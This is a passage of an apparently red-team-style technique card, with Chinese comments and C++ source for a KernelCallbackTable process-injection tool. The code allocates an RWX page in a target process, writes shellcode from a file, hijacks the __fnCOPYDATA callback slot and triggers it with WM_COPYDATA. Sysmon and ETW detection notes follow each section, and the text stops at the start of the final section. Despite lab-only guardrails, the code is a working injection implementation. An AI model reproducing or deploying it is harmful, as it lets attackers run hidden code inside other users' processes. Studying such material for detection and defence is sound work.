    if (hasEnvConfig) cfg.configFile = envConfig;  // 环境变量低于命令行、高于默认宏
    if (c.config) cfg.configFile = c.configVal; // --config 优先于 CSKF_CONFIG
    bool explicitConfig = c.config || hasEnvConfig;  // 显式路径必须可读，默认路径不存在可跳过
    // JSON 层：显式指定不存在退出 1；默认路径不存在跳过；语法错误退出 3。
    JsonObject json;
    std::ifstream f(cfg.configFile, std::ios::binary | std::ios::ate);  // 二进制打开并定位末尾取长度
    if (!f) {
        if (explicitConfig) {
            log.Emit(kError, "fatal", kExitArg, "explicit config file missing", "E_ARG: --config not readable");  // 显式配置不可读：退出 1
            return kExitArg;
        }
    } else {
        std::streamoff size = f.tellg();  // 取配置字节数，ParseJsonObject 内部再限制 1 MiB
        std::string text(size > 0 ? static_cast<size_t>(size) : 0, '\0');  // 按文件长度分配文本缓冲
        f.seekg(0, std::ios::beg); f.read(&text[0], text.size());  // 回开头一次读满
        std::string err;
        if (!ParseJsonObject(text, json, err)) {
            log.Emit(kError, "fatal", kExitVerify, "invalid config JSON", err);  // BOM/语法/重复键/嵌套均归 E_JSON(3)
            return kExitVerify;
        }
    }
    bool dummy = false;  // 占位标记，接收非布局字段的存在性而不修改 cfg
    // JsonUint/JsonStr lambda：仅做 JSON 字段的类型检查与取值，缺失字段原样跳过。
    auto JsonUint = [&](const char* k, uint32_t& v, bool& set) -> bool {
        return ApplyJsonUint(json, k, v, set);
    };
    auto JsonStr = [&](const char* k, std::string& v) -> bool {
        auto it = json.find(k); if (it == json.end()) return true;  // 缺失字段保持下层值
        if (!it->second.isString) return false;  // 字符串字段类型不符归 E_VERIFY(3)
        v = it->second.text; return true;
    };
    // 一次校验全部 JSON 整数字段（含五项布局）与字符串字段；类型不符不打印字段值。
    if (!JsonUint("target_pid", cfg.targetPid, dummy) || !JsonUint("build_number", cfg.layout.buildNumber, cfg.layout.buildNumberSet) || !JsonUint("peb_params_offset", cfg.layout.pebParamsOffset, cfg.layout.pebParamsOffsetSet) || !JsonUint("peb_callback_offset", cfg.layout.pebCallbackOffset, cfg.layout.pebCallbackOffsetSet) || !JsonUint("params_callback_offset", cfg.layout.paramsCallbackOffset, cfg.layout.paramsCallbackOffsetSet) || !JsonUint("slot_index", cfg.layout.copyDataSlotIndex, cfg.layout.copyDataSlotIndexSet) || !JsonUint("timeout_ms", cfg.timeoutMs, dummy) || !JsonStr("shellcode_file", cfg.shellcodeFile) || !JsonStr("lab_root", cfg.labRoot)) {
        log.Emit(kError, "fatal", kExitVerify, "config field type mismatch", "E_VERIFY: integer/string expected");
        return kExitVerify;  // 整数字段为字符串或越界时退出 3
    }
    std::string jl;
    if (json.count("log_level")) {  // 日志级别为枚举字符串，需单独解析
        jl = json["log_level"].text;
        if (!json["log_level"].isString || !ParseLogLevel(jl, cfg.logLevel)) {
            log.Emit(kError, "fatal", kExitVerify, "invalid log_level", "E_VERIFY: enum");
            return kExitVerify;  // 非法枚举值归 3，不继续合并
        }
    }
    int unknown = 0;  // 未知字段只计数，不输出字段名与值
    static const char* kKnown[] = {"target_pid", "shellcode_file", "log_level", "build_number",
        "peb_params_offset", "peb_callback_offset", "params_callback_offset", "slot_index",
        "timeout_ms", "lab_root"};  // 本卡识别的十个配置键白名单
    for (const auto& kv : json) {
        bool known = false;
        for (const char* k : kKnown) if (kv.first == k) { known = true; break; }
        if (!known) ++unknown;  // 不在白名单中的键只累加计数
    }
    if (unknown) log.Emit(kWarn, "config.unknown", kExitOk, "unknown config fields ignored", "", NumField("count", static_cast<unsigned long long>(unknown)));  // 只记一次计数告警
    // 环境变量层：数字解析失败退出 3 (E_VERIFY)。
    std::string e;
    // 逐个应用 CSKF_* 数字环境变量，覆盖 JSON 层；任一项非法即退出 3。
    if (!ApplyEnvUint("CSKF_TARGET_PID", cfg.targetPid, dummy) || !ApplyEnvUint("CSKF_BUILD_NUMBER", cfg.layout.buildNumber, cfg.layout.buildNumberSet) || !ApplyEnvUint("CSKF_PEB_PARAMS_OFFSET", cfg.layout.pebParamsOffset, cfg.layout.pebParamsOffsetSet) || !ApplyEnvUint("CSKF_PEB_CALLBACK_OFFSET", cfg.layout.pebCallbackOffset, cfg.layout.pebCallbackOffsetSet) || !ApplyEnvUint("CSKF_PARAMS_CALLBACK_OFFSET", cfg.layout.paramsCallbackOffset, cfg.layout.paramsCallbackOffsetSet) || !ApplyEnvUint("CSKF_COPYDATA_SLOT_INDEX", cfg.layout.copyDataSlotIndex, cfg.layout.copyDataSlotIndexSet) || !ApplyEnvUint("CSKF_TIMEOUT_MS", cfg.timeoutMs, dummy)) {
        log.Emit(kError, "fatal", kExitVerify, "bad CSKF_* numeric env", "E_VERIFY");
        return kExitVerify;  // 如 CSKF_TARGET_PID=abc 归 3
    }
    if (GetEnv("CSKF_SHELLCODE_FILE", e)) cfg.shellcodeFile = e;  // 非空桩路径覆盖 JSON
    if (GetEnv("CSKF_LAB_ROOT", e)) cfg.labRoot = e;  // 非空 lab-root 覆盖 JSON
    if (GetEnv("CSKF_LOG_LEVEL", e) && !ParseLogLevel(e, cfg.logLevel)) {
        log.Emit(kError, "fatal", kExitVerify, "bad CSKF_LOG_LEVEL", "E_VERIFY"); return kExitVerify;  // 非法枚举归 3
    }
    if (cfg.timeoutMs < 100 || cfg.timeoutMs > 600000) {
        log.Emit(kError, "fatal", kExitVerify, "timeout_ms out of 100..600000", "E_VERIFY"); return kExitVerify;  // 统一校验合并后的超时范围
    }
    // 命令行层最终覆盖（最高优先级）
    if (c.pid) cfg.targetPid = c.pidVal;
    if (c.shellcode) cfg.shellcodeFile = c.shellcodeVal;
    if (c.logLevel) ParseLogLevel(c.logLevelVal, cfg.logLevel);  // ParseCli 已校验枚举，此处必然成功
    if (c.labRoot) cfg.labRoot = c.labRootVal;
    if (c.timeout) cfg.timeoutMs = c.timeoutVal;  // ParseCli 已校验 100..600000
    // 五项布局值由命令行提供时同时置位显式标记，避免被判定为未核实。
    if (c.build) { cfg.layout.buildNumber = c.buildVal; cfg.layout.buildNumberSet = true; }
    if (c.pebParams) { cfg.layout.pebParamsOffset = c.pebParamsVal; cfg.layout.pebParamsOffsetSet = true; }
    if (c.pebCallback) { cfg.layout.pebCallbackOffset = c.pebCallbackVal; cfg.layout.pebCallbackOffsetSet = true; }
    if (c.paramsCallback) { cfg.layout.paramsCallbackOffset = c.paramsCallbackVal; cfg.layout.paramsCallbackOffsetSet = true; }
    if (c.slot) { cfg.layout.copyDataSlotIndex = c.slotVal; cfg.layout.copyDataSlotIndexSet = true; }
    log.minLevel = cfg.logLevel;  // 合并完成后才生效，保证上述 fatal/WARN 按最终级别输出
    // 合并后校验：必填占位符与布局范围。布局不可核实则退出 3，不回退硬编码。
    if (cfg.targetPid == 0 || cfg.targetPid == 4 || cfg.targetPid == GetCurrentProcessId() || cfg.shellcodeFile.empty()) {
        log.Emit(kError, "fatal", kExitArg, "missing or invalid required placeholder", "E_ARG: target_pid/shellcode_file");
        return kExitArg;  // PID 0/4/自身或缺桩路径均拒绝
    }
    if (!cfg.layout.Complete()) {
        log.Emit(kError, "layout.unverified", kExitVerify, "build number and layout offsets must be verified on target build", "E_VERIFY: provide --build-number/--peb-params-offset/--peb-callback-offset/--params-callback-offset/--slot-index");
        return kExitVerify;  // 五项缺任一项即退出 3，不打开目标进程
    }
    const LayoutConfig& L = cfg.layout;
    // sane：核对构建号范围、偏移 8 字节对齐与上限、slotIndex<=8191、
    // 各偏移+8 落在读取缓冲内，以及表读取字节数不超过 64 KiB，防止畸形值造成越界读。
    bool sane = L.buildNumber >= 1000 && L.buildNumber <= 99999 &&
        L.pebParamsOffset <= 0x100 && (L.pebParamsOffset % 8) == 0 &&
        L.pebCallbackOffset <= 0x100 && (L.pebCallbackOffset % 8) == 0 &&
        L.paramsCallbackOffset <= 0x400 && (L.paramsCallbackOffset % 8) == 0 &&
        L.copyDataSlotIndex <= 8191 &&
        L.pebParamsOffset + 8 <= kPebReadSize && L.pebCallbackOffset + 8 <= kPebReadSize &&
        L.paramsCallbackOffset + 8 <= kParamsReadSize &&
        (static_cast<size_t>(L.copyDataSlotIndex) + 1) * sizeof(ULONG_PTR) <= kMaxTableBytes;
    if (!sane) {
        log.Emit(kError, "layout.range", kExitVerify, "layout offsets or slot index out of range", "E_VERIFY: verify with target build symbols/debugger");
        return kExitVerify;  // 越界或非对齐布局在打开进程前拒绝
    }
    // config.loaded 只记录数值型摘要，不打印配置原文、桩内容或路径
    log.Emit(kInfo, "config.loaded", kExitOk, "config merged", "", NumField("pid", cfg.targetPid) + "," + NumField("os_build", L.buildNumber) +"," + NumField("slot_index", L.copyDataSlotIndex) + "," + NumField("bytes", cfg.timeoutMs));
    return kExitOk;
}
```
条件：见卡头前提；本段另需显式 `--config`/`CSKF_CONFIG` 路径可读，五项布局值全部显式提供且经目标构建号复核，超时在 100..600000 ms 内。
检测/噪声：读取本地配置属于本机文件操作，不产生目标侧改动；未知字段只记一次 `config.unknown` 计数 WARN，配置值不整体打印；不创建进程或远程线程。

### 8. 主流程前置准备、目标护栏与 PEB/回调表双路径读校验

`LoadApiAndPayload`、`CheckTargetSafety` 与 `ReadCallbackLayout` 把原主流程的前置准备与目标读校验拆为行为等价的辅助函数：先解析 ntdll 导出、核对构建号并读入 1 B–16 MiB 桩字节，再核对映像黑名单、`--lab-root`、双端 AMD64 与非 PPL，最后从 PBI 取 PEB，交叉核对 PEB 与 `RTL_USER_PROCESS_PARAMETERS` 两处回调表指针，保存 `__fnCOPYDATA` 原指针并校验其落在 `user32.dll`、定位可见顶层窗口。三者返回 0 才允许进入写入阶段；3/4/1 分别表示校验失败、权限拒绝或无窗口，任何失败都不打开目标进程或改动目标内存。

```cpp
// KernelCallbackTable注入.cpp 第 8/10 段：主流程前置准备、目标护栏与 PEB/回调表双路径读校验
// LoadApiAndPayload：解析 ntdll 导出、核对本机 OS 构建号并读入桩文件（Run 的前置等价子函数）。
// 输入 cfg/log，输出 api/osBuild/payload；返回 0 表示成功，
// 3 表示导出解析失败或构建号不匹配（E_VERIFY/E_VERSION），桩读取失败则透传 LoadPayload 的 rc（1/2/3/4）。
// 全部失败分支均不打开目标进程，也不触碰远程内存。
int LoadApiAndPayload(const Config& cfg, const Logger& log, NativeApi& api,
                      uint32_t& osBuild, std::vector<unsigned char>& payload) {
    if (!LoadNativeApi(api)) {
        log.Emit(kError, "api.fail", kExitVerify, "ntdll exports unavailable", "E_VERIFY: Nt* export resolve failed");  // 任一导出缺失即停止
        return kExitVerify;
    }
    osBuild = LocalBuildNumber(api);  // 取本机真实构建号作为布局可信度前提
    if (osBuild == 0 || osBuild != cfg.layout.buildNumber) {
        log.Emit(kError, "os.build_mismatch", kExitVerify, "configured build number does not match local OS build", "E_VERSION: verify layout on target build", NumField("os_build", osBuild) + "," + NumField("pid", cfg.targetPid));
        return kExitVerify;  // 构建号不符则不采信任何布局偏移
    }
    int rc = kExitOk; std::string err;
    if (!LoadPayload(cfg.shellcodeFile, payload, rc, err)) {
        log.Emit(kError, "payload.load", rc, "failed to load local shellcode file", err); return rc;  // 空文件/超长/短读均提前返回
    }
    return kExitOk;  // 前置准备完成
}
// CheckTargetSafety：检查目标映像名黑名单、可选 lab-root 前缀、双端 AMD64 与非 PPL 保护级别。
// 输入 cfg/log/api 与已打开的 hProc；返回 0 表示通过，1 表示映像名/靶场前缀拒绝（E_ARG），
// 3 表示架构不符（E_VERIFY），4 表示无法识别映像或目标为受保护/PPL 进程（E_PERM）。
// 任一失败都在远程读写之前返回，目标未被修改。
int CheckTargetSafety(const Config& cfg, const Logger& log, const NativeApi& api, HANDLE hProc) {
    wchar_t imagePath[MAX_PATH] = {}; DWORD imgLen = MAX_PATH;  // 接收完整路径与实际字符数
    if (!QueryFullProcessImageNameW(hProc, 0, imagePath, &imgLen)) {
        log.Emit(kError, "target.info", kExitPerm, "QueryFullProcessImageNameW failed", "E_PERM: cannot identify target image", NumField("pid", cfg.targetPid));
        return kExitPerm;  // 无法确认映像即按权限失败退出
    }
    std::wstring wp(imagePath);  // 转为宽字符串以便大小写不敏感比较
    std::transform(wp.begin(), wp.end(), wp.begin(), [](wchar_t ch) { return static_cast<wchar_t>(std::towlower(ch)); });  // 整串转小写匹配黑名单
    size_t slash = wp.find_last_of(L"\\/");  // 仅取最后一段文件名，避免路径前缀绕过
    if (IsBlockedImage(slash == std::wstring::npos ? wp : wp.substr(slash + 1))) {
        log.Emit(kError, "target.reject", kExitArg, "system critical image rejected", "E_ARG: blocked target image", NumField("pid", cfg.targetPid));
        return kExitArg;  // 系统关键进程黑名单命中
    }
    if (!cfg.labRoot.empty()) {  // 可选 --lab-root：要求完整映像路径以该前缀开头
        std::string root(cfg.labRoot.begin(), cfg.labRoot.end()), img(imagePath, imagePath + imgLen);  // 按实际返回长度截断路径
        auto Lower = [](unsigned char ch) { return static_cast<char>(std::tolower(ch)); };  // 单字节小写转换（路径按 ANSI 代码页传入）
        std::transform(root.begin(), root.end(), root.begin(), Lower);
        std::transform(img.begin(), img.end(), img.begin(), Lower);  // 两侧统一小写后比较前缀
        if (img.rfind(root, 0) != 0) {
            log.Emit(kError, "target.lab_root_reject", kExitArg, "target image outside configured lab root", "E_ARG: only self-built lab test processes allowed", NumField("pid", cfg.targetPid));
            return kExitArg;  // 不在靶场目录内：拒绝
        }
    }
    USHORT localMachine = 0, nativeMachine = 0, targetMachine = 0, targetNative = 0;  // 接收本机与目标进程架构及原生架构
    // IsWow64Process2 校验注入端为 AMD64、目标非 WOW64 且原生架构为 AMD64；非 WOW64 时 pProcessMachine 为 UNKNOWN。
    if (!IsWow64Process2(GetCurrentProcess(), &localMachine, &nativeMachine) || !IsWow64Process2(hProc, &targetMachine, &targetNative) || localMachine != IMAGE_FILE_MACHINE_AMD64 || targetMachine != IMAGE_FILE_MACHINE_UNKNOWN || targetNative != IMAGE_FILE_MACHINE_AMD64) {
        log.Emit(kError, "arch.fail", kExitVerify, "x64-to-x64 requirement not met", "E_VERIFY: IsWow64Process2 failed or non-AMD64 target", NumField("pid", cfg.targetPid));
        return kExitVerify;
    }
    BYTE prot[8] = {}; ULONG protLen = 0; // ProcessProtectionInformation=0x3D，首字节低 3 位为 Type
    NTSTATUS st = api.QueryInformationProcess(hProc, 0x3D, prot, sizeof(prot), &protLen);  // 查询目标进程保护级别
    if (NT_SUCCESS(st) && protLen >= 4 && (prot[0] & 0x07) != 0) {
        log.Emit(kError, "protection.reject", kExitPerm, "protected/PPL process rejected", "E_PERM: ProcessProtectionInformation Type != 0", NumField("pid", cfg.targetPid));
        return kExitPerm;  // Type 非 0 表示 PPL/受保护进程
    }
    return kExitOk;  // 全部护栏通过
}
// ReadCallbackLayout：查询 PBI、双路径读 PEB 与 ProcessParameters 交叉核对回调表指针，
// 保存 __fnCOPYDATA 原指针并校验其位于 user32.dll，最后 EnumWindows 定位可见顶层窗口。
// 输入 cfg/log/api/hProc，输出 kctFromPeb/slotAddr/originalSlot/hwnd；
// 返回 0 表示校验通过，3 表示读取/布局/槽位校验失败，4 表示 PBI 查询权限被拒，
// 1 表示目标无可见顶层窗口。任何失败均发生在写入之前，目标回调表未被改动。
int ReadCallbackLayout(const Config& cfg, const Logger& log, const NativeApi& api, HANDLE hProc,
                       ULONG_PTR& kctFromPeb, PVOID& slotAddr, ULONG_PTR& originalSlot, HWND& hwnd) {
    // 调用链 1：ProcessBasicInformation(0) 取目标 PEB 地址；核对 48 字节返回长度。
    ProcessBasicInformationX64 pbi{}; ULONG retLen = 0;
    NTSTATUS st = api.QueryInformationProcess(hProc, 0, &pbi, sizeof(pbi), &retLen);
    if (!NT_SUCCESS(st) || retLen != sizeof(pbi) || !IsCanonicalUserAddress(pbi.PebBaseAddress)) {
        log.Emit(kError, "pbi.fail", RcFromNtStatus(st), "NtQueryInformationProcess(ProcessBasicInformation) failed", std::string("E_NTSTATUS: ") + NtStatusName(st) + " " + HexStatus(st), NumField("pid", cfg.targetPid) + "," + NumField("nt_status", static_cast<unsigned int>(st)));
        return RcFromNtStatus(st);  // NTSTATUS 归类：权限 4、句柄/内存 2、其余 3
    }
    // 调用链 2：NtReadVirtualMemory 读 PEB，取 ProcessParameters 与 KernelCallbackTable。
    unsigned char pebBuf[kPebReadSize] = {};
    if (!ReadRemoteExact(api, hProc, reinterpret_cast<PVOID>(pbi.PebBaseAddress), pebBuf, sizeof(pebBuf))) {
        log.Emit(kError, "peb.read_fail", kExitVerify, "cannot read target PEB", "E_VERIFY: NtReadVirtualMemory on PEB failed", NumField("pid", cfg.targetPid));
        return kExitVerify;  // 读取失败或短读统一按校验失败
    }
    ULONG_PTR pebParams = 0; kctFromPeb = 0;
    std::memcpy(&pebParams, pebBuf + cfg.layout.pebParamsOffset, sizeof(ULONG_PTR));  // 按配置偏移从 PEB 缓冲取 8 字节指针
    std::memcpy(&kctFromPeb, pebBuf + cfg.layout.pebCallbackOffset, sizeof(ULONG_PTR));  // 按配置偏移取回调表基址
    if (!IsCanonicalUserAddress(pebParams) || !IsCanonicalUserAddress(kctFromPeb)) {
        log.Emit(kError, "peb.fields_invalid", kExitVerify, "PEB ProcessParameters or KernelCallbackTable pointer invalid", "E_VERIFY: re-check offsets on target build", NumField("pid", cfg.targetPid));
        return kExitVerify;  // 指针不合法说明偏移与构建号不符
    }
    // 调用链 3：读 RTL_USER_PROCESS_PARAMETERS，与 PEB 路径交叉核对回调表指针。
    // 清单提及的 RTL_USER_PROCESS_PARAMETERS+0x78 与通用 x64 布局冲突，
    // 故只采信经配置复核的偏移，并以双路径一致性作硬校验。
    unsigned char paramsBuf[kParamsReadSize] = {};
    if (!ReadRemoteExact(api, hProc, reinterpret_cast<PVOID>(pebParams), paramsBuf, sizeof(paramsBuf))) {
        log.Emit(kError, "params.read_fail", kExitVerify, "cannot read RTL_USER_PROCESS_PARAMETERS", "E_VERIFY: NtReadVirtualMemory on ProcessParameters failed", NumField("pid", cfg.targetPid));
        return kExitVerify;
    }
    ULONG_PTR kctFromParams = 0;
    std::memcpy(&kctFromParams, paramsBuf + cfg.layout.paramsCallbackOffset, sizeof(ULONG_PTR));  // 按配置偏移取第二条路径的回调表指针
    if (kctFromParams != kctFromPeb) {
        log.Emit(kError, "layout.verify", kExitVerify, "callback table pointer mismatch between PEB and ProcessParameters", "E_VERIFY: layout offsets do not match target build", NumField("pid", cfg.targetPid));
        return kExitVerify;  // 双路径不一致即拒绝后续写入
    }
    // 调用链 4：读回调表前 (slotIndex+1)*8 字节，保存 __fnCOPYDATA 原指针。
    SIZE_T tableBytes = (static_cast<size_t>(cfg.layout.copyDataSlotIndex) + 1) * sizeof(ULONG_PTR);  // 按槽位索引计算需读取的表长度
    std::vector<unsigned char> tableBuf(tableBytes, 0);
    if (!ReadRemoteExact(api, hProc, reinterpret_cast<PVOID>(kctFromPeb), tableBuf.data(), tableBuf.size())) {
        log.Emit(kError, "table.read_fail", kExitVerify, "cannot read KernelCallbackTable", "E_VERIFY: NtReadVirtualMemory on callback table failed", NumField("pid", cfg.targetPid));
        return kExitVerify;
    }
    slotAddr = reinterpret_cast<unsigned char*>(kctFromPeb) +
               static_cast<size_t>(cfg.layout.copyDataSlotIndex) * sizeof(ULONG_PTR);  // 目标槽位地址 = 表基址 + 索引×8
    originalSlot = 0;
    std::memcpy(&originalSlot, tableBuf.data() +
                static_cast<size_t>(cfg.layout.copyDataSlotIndex) * sizeof(ULONG_PTR), sizeof(ULONG_PTR));  // 从本地缓冲取原 8 字节函数指针
    if (!IsCanonicalUserAddress(originalSlot) || !IsInsideUser32(originalSlot, cfg.targetPid)) {
        log.Emit(kError, "slot.verify", kExitVerify, "original callback slot does not point into user32.dll", "E_VERIFY: wrong slot index or unverified table layout", NumField("pid", cfg.targetPid) + "," + NumField("slot_index", cfg.layout.copyDataSlotIndex));
        return kExitVerify;  // 原槽位不在 user32.dll：索引或布局错误
    }
    log.Emit(kInfo, "table.verified", kExitOk, "PEB, ProcessParameters and __fnCOPYDATA slot cross-checked", "", NumField("pid", cfg.targetPid) + "," +NumField("peb", static_cast<unsigned long long>(pbi.PebBaseAddress)) + "," +NumField("callback_table", static_cast<unsigned long long>(kctFromPeb)) + "," +NumField("slot_index", cfg.layout.copyDataSlotIndex) + "," +NumField("slot_original", static_cast<unsigned long long>(originalSlot)));
    // 触发前确认目标有可见顶层窗口；无窗口时直接退出，不改动回调表。
    WindowSearch search; search.pid = cfg.targetPid;  // 设定待查找的目标 PID
    EnumWindows(EnumWindowCb, reinterpret_cast<LPARAM>(&search));  // 枚举桌面顶层窗口并回填首个匹配项
    if (!search.found) {
        log.Emit(kError, "window.not_found", kExitArg, "no visible top-level window for target PID", "E_NOT_FOUND: target needs user32 window and message loop", NumField("pid", cfg.targetPid));
        return kExitArg;
    }
    hwnd = search.found;  // 输出窗口句柄供后续 SendMessageTimeoutW 使用
    return kExitOk;
}
```
条件：见卡头前提；本段另需本机 `ntdll.dll` 导出齐全、`<SHELLCODE_FILE>` 可读且非空不超过 16 MiB、配置构建号与 `RtlGetVersion` 一致；目标非 PPL/关键系统映像、位于 `--lab-root` 下、为 AMD64 原生进程且存在可见顶层窗口；PEB 双路径回调表指针一致且原槽位落在 `user32.dll`。
检测/噪声：本地导出解析、版本查询与桩文件读取无独立系统遥测；跨进程句柄访问与目标读取可被 Sysmon 10（ProcessAccess，`GrantedAccess=0x438`）与 ETW-TI `READVM`/`NtQueryInformationProcess` 观测；本段未执行任何写入，不产生远程页分配或回调表篡改事件。

### 9. 桩写入、槽位覆写与 WM_COPYDATA 触发清理

`WritePayloadAndOverwriteSlot` 负责远程分配 RWX 页、写入无害桩、刷新指令缓存并用 `NtWriteVirtualMemory` 覆写单个 `__fnCOPYDATA` 槽位，同时启用传入的恢复与内存守卫；`TriggerAndCleanup` 构造 `COPYDATASTRUCT`、以 `SMTO_ABORTIFHUNG|SMTO_BLOCK` 发送 `WM_COPYDATA`，随后恢复原槽位并读回校验。超时、UIPI 被拒或恢复失败时跳过 `VirtualFreeEx` 并记 `cleanup.skip`，成功则返回 0。

```cpp
// KernelCallbackTable注入.cpp 第 9/10 段：桩写入、槽位覆写与 WM_COPYDATA 触发清理
// WritePayloadAndOverwriteSlot：分配远程可执行页、写桩、刷新指令缓存并覆写回调槽位。
// 输入 cfg/log/api/hProc/payload/slotAddr/originalSlot 及 Run 持有的两个守卫引用，无直接返回值以外的输出；
// 返回 0 表示覆写成功且恢复守卫已 armed，非 0 表示分配/写入/覆写失败（1/2/3/4），
// 由守卫按 armed 状态恢复槽位并释放远程页。
int WritePayloadAndOverwriteSlot(const Config& cfg, const Logger& log, const NativeApi& api,
                                 HANDLE hProc, const std::vector<unsigned char>& payload,
                                 PVOID slotAddr, ULONG_PTR originalSlot,
                                 RemoteMemGuard& memGuard, SlotRestoreGuard& restoreGuard) {
    // 调用链 5：VirtualAllocEx + WriteProcessMemory 写自备无害桩，刷新指令缓存。
    PVOID remoteBase = VirtualAllocEx(hProc, nullptr, payload.size(),
                                      MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);  // 提交并保留 RWX 私有页，不指定基址
    if (!remoteBase) {
        DWORD e = GetLastError(); int r = RcFromWin32(e);  // 拒绝访问归 4，其余归 2
        log.Emit(kError, "alloc.fail", r, "VirtualAllocEx failed", "E_PERM or E_INTERNAL: remote executable allocation denied", NumField("pid", cfg.targetPid) + "," + NumField("nt_status", e));
        return r;
    }
    memGuard.hProc = hProc; memGuard.base = remoteBase; memGuard.armed = true;  // 登记远程页，确保后续失败也能释放
    SIZE_T written = 0;
    if (!WriteProcessMemory(hProc, remoteBase, payload.data(), payload.size(), &written) || written != payload.size()) {
        DWORD e = GetLastError();
        int r = (written != payload.size()) ? kExitVerify : RcFromWin32(e);  // 短写归 3，API 失败按 Win32 归类
        log.Emit(kError, "write.fail", r, "WriteProcessMemory failed or short write", "E_VERIFY or E_PERM: payload write incomplete", NumField("pid", cfg.targetPid) + "," + NumField("bytes", written));
        return r;  // 失败时 memGuard 析构释放刚分配的页
    }
    FlushInstructionCache(hProc, remoteBase, payload.size());  // 写入可执行页后刷新目标指令缓存
    log.Emit(kInfo, "payload.ready", kExitOk, "shellcode written to remote executable page", "", NumField("pid", cfg.targetPid) + "," +NumField("remote_base", reinterpret_cast<unsigned long long>(remoteBase)) + "," +NumField("bytes", payload.size()));
    // 调用链 6：NtWriteVirtualMemory 覆写单个回调槽位，并启用恢复守卫。
    PVOID newSlot = remoteBase; written = 0;  // 新槽位值即远程桩基址；written 接收实写字节数
    NTSTATUS st = api.WriteVirtualMemory(hProc, slotAddr, &newSlot, sizeof(ULONG_PTR), &written);
    if (!NT_SUCCESS(st) || written != sizeof(ULONG_PTR)) {
        log.Emit(kError, "slot.overwrite_fail", RcFromNtStatus(st), "NtWriteVirtualMemory on callback slot failed", std::string("E_NTSTATUS: ") + NtStatusName(st) + " " + HexStatus(st), NumField("pid", cfg.targetPid) + "," + NumField("nt_status", static_cast<unsigned int>(st)));
        return RcFromNtStatus(st);  // 覆写失败：槽位未改动，memGuard 释放远程页
    }
    restoreGuard.armed = true;  // 覆写成功后才启用恢复守卫
    FlushInstructionCache(hProc, slotAddr, sizeof(ULONG_PTR));  // 刷新槽位所在页的指令缓存
    log.Emit(kInfo, "slot.overwritten", kExitOk, "callback slot replaced with remote stub", "", NumField("pid", cfg.targetPid) + "," + NumField("slot_index", cfg.layout.copyDataSlotIndex));
    return kExitOk;
}
// TriggerAndCleanup：用 WM_COPYDATA 触发回调，然后恢复原槽位并按结果决定是否释放远程页。
// 输入 cfg/log/hProc/hwnd 与 Run 持有的两个守卫引用；返回 0 表示投递、恢复与释放全部完成，
// 超时/UIPI 被拒按 RcFromWin32 返回 2/4，槽位恢复失败返回 2；
// 超时、被拒或恢复失败时均把 memGuard.armed 置 false 并记 cleanup.skip，避免释放可能仍被执行的页。
int TriggerAndCleanup(const Config& cfg, const Logger& log, HANDLE hProc, HWND hwnd,
                      RemoteMemGuard& memGuard, SlotRestoreGuard& restoreGuard) {
    // 调用链 7：跨进程 SendMessageTimeoutW(WM_COPYDATA) 触发。COPYDATASTRUCT
    // 由发送方持有、系统封送；lpData 仅用无害短串 "cskf"（4 字节）。
    const char kMsg[] = "cskf";
    COPYDATASTRUCT cds{};
    cds.dwData = static_cast<ULONG_PTR>(1);  // 应用自定义消息标识
    cds.cbData = static_cast<DWORD>(sizeof(kMsg) - 1);  // 不含结尾 NUL 的 4 字节
    cds.lpData = const_cast<char*>(kMsg);  // 指向只读无害短串
    DWORD_PTR msgResult = 0;
    SetLastError(0);  // 清零上次错误码，便于准确判读 SendMessageTimeoutW 的失败原因
    BOOL sent = SendMessageTimeoutW(hwnd, WM_COPYDATA, 0, reinterpret_cast<LPARAM>(&cds),
                                    SMTO_ABORTIFHUNG | SMTO_BLOCK, cfg.timeoutMs, &msgResult);  // 阻塞等待但目标无响应时按时返回
    DWORD sendErr = GetLastError();  // 保存消息发送错误码（ERROR_TIMEOUT / ERROR_ACCESS_DENIED 等）
    bool restored = restoreGuard.Restore(log, cfg.targetPid);  // 无论投递成败先恢复原槽位并读回校验
    if (!sent) {
        // 超时/UIPI 被拒：尝试恢复槽位，但回调可能仍在执行，绝不释放远程页。
        memGuard.armed = false;  // 跳过 VirtualFreeEx，防止释放仍可能被执行的代码页
        int r = RcFromWin32(sendErr);  // ERROR_TIMEOUT 归 2，ERROR_ACCESS_DENIED 归 4
        log.Emit(kError, "send.fail", r, "SendMessageTimeoutW(WM_COPYDATA) did not complete", std::string("E_WIN32: ") + std::to_string(sendErr), NumField("pid", cfg.targetPid) + "," +NumField("hwnd", reinterpret_cast<unsigned long long>(hwnd)) + "," +NumField("nt_status", sendErr));
        log.Emit(kWarn, "cleanup.skip", r, "remote executable page intentionally kept; terminate test process or restore VM snapshot", "", NumField("pid", cfg.targetPid));
        return restored ? r : kExitNet;  // 恢复失败时统一按 E_INTERNAL(2) 返回
    }
    log.Emit(kInfo, "send.ok", kExitOk, "WM_COPYDATA delivered; delivery is not proof of stub semantics", "", NumField("pid", cfg.targetPid) + "," +NumField("hwnd", reinterpret_cast<unsigned long long>(hwnd)) + "," +NumField("bytes", sizeof(kMsg) - 1));  // 非 0 只表示消息被处理，不代表桩行为正确
    if (!restored) {
        memGuard.armed = false; // 槽位恢复失败时保留页，避免后续回调落入悬空指针
        log.Emit(kWarn, "cleanup.skip", kExitNet, "remote page kept because slot restore failed", "", NumField("pid", cfg.targetPid));
        return kExitNet;
    }
    log.Emit(kInfo, "run.ok", kExitOk, "slot restored and remote page released", "", NumField("pid", cfg.targetPid));  // 守卫随后析构释放远程页并关闭句柄
    return kExitOk;
}
```
条件：见卡头前提；本段另需目标窗口处于同会话同桌面、可处理 `WM_COPYDATA`，且目标允许 RWX 私有页分配与回调表 8 字节覆写；超时为 100–600000 ms。
检测/噪声：Sysmon 10/ETW-TI `ALLOCVM`/`WRITEVM`（`REMOTE`）、私有 RWX 页与回调表项脱离 `user32.dll` 可观测；跨进程 `SendMessageTimeoutW(WM_COPYDATA)` 触发 `KeUserModeCallback` 链，通常由 EDR 而非 Sysmon 默认配置记录；超时或恢复失败分支记 `cleanup.skip` 并保留远程页。

### 10. 主流程编排、帮助与程序入口

`Run` 依原调用链顺序编排前述等价辅助函数，并在作用域内持有 `HandleGuard`/`RemoteMemGuard`/`SlotRestoreGuard` 以保证析构顺序不变；`--selftest` 在加载 API 与桩后直接返回 0，不打开目标进程。`PrintHelp` 打印用法，`main` 合并配置、处理 `--help` 与异常兜底并透传 `Run` 的退出码。

```cpp
// KernelCallbackTable注入.cpp 第 10/10 段：主流程编排、帮助与程序入口
// Run：KernelCallbackTable 注入主流程，按原顺序编排 LoadApiAndPayload、CheckTargetSafety、
